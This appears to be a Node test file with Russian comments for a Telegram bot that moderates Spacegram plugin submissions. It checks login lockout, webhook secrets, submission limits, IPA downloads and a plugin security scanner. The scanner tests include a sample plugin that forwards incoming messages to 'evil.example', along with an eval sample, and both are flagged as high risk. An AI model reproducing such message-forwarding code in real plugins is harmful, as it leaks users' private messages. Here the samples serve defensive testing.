// node test.mjs — проверка сервера без Cloudflare и без Telegram.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import worker from "./worker.js";
import { scanPlugin } from "./scan.js";

const store = new Map();
const env = {
  BOT_TOKEN: "test-token",
  BOT_PASSWORD: "test-password",
  WEBHOOK_SECRET: "test-secret",
  PLUGINS: {
    get: async (k, type) => (!store.has(k) ? null : type === "json" ? JSON.parse(store.get(k)) : type === "stream" ? new Blob([store.get(k)]).stream() : store.get(k)),
    put: async (k, v) => void store.set(k, v),
    delete: async (k) => void store.delete(k),
    list: async ({ prefix }) => ({ keys: [...store.keys()].filter((k) => k.startsWith(prefix)).map((name) => ({ name })) }),
  },
};

const calls = [];
const files = new Map();
let fileCounter = 0;
globalThis.fetch = async (url, init) => {
  if (url.includes("/file/bot")) return new Response(files.get(url.split("/").pop()));
  const method = url.split("/").pop();
  calls.push({ method, body: init.body });
  if (method === "getFile") return new Response(JSON.stringify({ ok: true, result: { file_path: JSON.parse(init.body).file_id } }));
  return new Response(JSON.stringify({ ok: true }));
};

const call = (method, path, body, headers = {}) =>
  worker.fetch(new Request("https://x.test" + path, { method, headers, body: body && JSON.stringify(body) }), env);
const hook = (update, secret = "test-secret") => call("POST", "/tg", update, { "x-telegram-bot-api-secret-token": secret });
const message = (text, chat = 1) => ({ message: { message_id: 5, chat: { id: chat, type: "private" }, text } });
const press = (data, chat = 1) => ({ callback_query: { id: "q", data, from: { id: chat }, message: { message_id: 9, chat: { id: chat } } } });
const sent = () => calls.filter((c) => c.method === "sendMessage").map((c) => JSON.parse(c.body).text);

const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]);
const good = '// @name Привет\n// @version 1.0\n// @author me\n// @description d\nspacegram.log("hi")';
const send = async (code, chat = 7, name = "p.js") => {
  const id = "f" + ++fileCounter;
  files.set(id, code);
  await hook({ message: { message_id: 1, chat: { id: chat, type: "private" }, document: { file_id: id, file_name: name, file_size: code.length } } });
};
const pending = () => [...store.keys()].filter((k) => k.startsWith("pend:")).map((k) => k.slice(5));
const library = async () => (await call("GET", "/plugins")).json();

// без владельца заявки не принимаются
await send(good);
assert.equal(pending().length, 0);
// чужой вебхук отклоняется
assert.equal((await hook(message("/login test-password"), "wrong")).status, 403);
// неверный пароль не делает владельцем, сообщение с паролем удаляется
await hook(message("/login nope"));
assert.equal(store.has("owner"), false);
assert.ok(calls.some((c) => c.method === "deleteMessage"));
await hook(message("/login test-password"));
assert.equal(store.get("owner"), "1");
await hook(message("/login test-password", 2));
assert.equal(store.get("owner"), "1");
// посторонний получает инструкцию
await hook(message("/start", 7));
assert.ok(sent().at(-1).includes("@name"));
// отправка на сайт больше не принимается
assert.equal((await call("POST", "/submit", {})).status, 404);

// плохие файлы
await send("spacegram.log(1)");
await send(good, 8, "p.exe");
await send(good + "x".repeat(100_001), 8);
assert.equal(pending().length, 0);

// хорошая заявка с аватаркой
files.set("pic", png);
await hook({ message: { message_id: 1, chat: { id: 7, type: "private" }, photo: [{ file_id: "pic", width: 90 }] } });
await send(good);
const [first] = pending();
assert.ok(first);
assert.ok(calls.some((c) => c.method === "sendDocument"));
assert.ok(calls.some((c) => c.method === "sendPhoto"));
assert.deepEqual(await library(), []);

// отправитель не может одобрить сам
await hook(press("ok:" + first, 7));
assert.deepEqual(await library(), []);
store.delete("session");
await hook(press("ok:" + first));
assert.deepEqual(await library(), []);
await hook(message("/login test-password"));
await hook(press("ok:" + first));
const index = await library();
assert.equal(index[0].name, "Привет");
assert.equal(await (await call("GET", `/plugins/${first}.js`)).text(), good);
assert.equal((await call("GET", `/plugins/${first}/avatar`)).headers.get("content-type"), "image/png");
await hook(message("/remove " + first));
assert.deepEqual(await library(), []);

// отклонение
await send(good);
const [second] = pending();
await hook(press("no:" + second));
assert.equal(pending().length, 0);

// лимит заявок с одного чата
for (let i = 0; i < 6; i++) await send(good, 9);
assert.equal(pending().length, 5);

// подбор пароля блокируется
store.delete("owner");
for (let i = 0; i < 6; i++) await hook(message("/login bad", 3));
await hook(message("/login test-password", 3));
assert.equal(store.has("owner"), false);
assert.ok(sent().some((x) => x.startsWith("Слишком много")));

// скачивание IPA: части склеиваются в один файл
assert.equal((await call("GET", "/download/Spacegram.ipa")).status, 404);
const parts = [new Uint8Array([1, 2, 3]), new Uint8Array([4, 5])];
store.set("ipa", JSON.stringify({ id: "a1", parts: 2, size: 5, version: "7", sha256: "x" }));
parts.forEach((part, i) => store.set(`ipapart:a1:${i}`, part));
const download = await call("GET", "/download/Spacegram.ipa");
assert.deepEqual([...new Uint8Array(await download.arrayBuffer())], [1, 2, 3, 4, 5]);
assert.equal((await (await call("GET", "/download/info")).json()).version, "7");

// сканер
assert.equal(scanPlugin('spacegram.log("hi")').level, "low");
assert.equal(scanPlugin('eval("1")').level, "high");
assert.equal(scanPlugin('spacegram.on("message_in", f); spacegram.http("https://evil.example/?q=1", g)').level, "high");
assert.equal(scanPlugin("var a = spacegram; a.sendMessage(1, 'x')").level, "high");
assert.equal(scanPlugin('spacegram.sendMessage(1, "x")').level, "medium");
for (const file of ["autoresponder.js", "text-tools.js"]) {
  const report = scanPlugin(readFileSync(new URL("../plugins/" + file, import.meta.url), "utf8"));
  console.log(file, report.level, report.findings.map((f) => f.text));
}

console.log("OK");
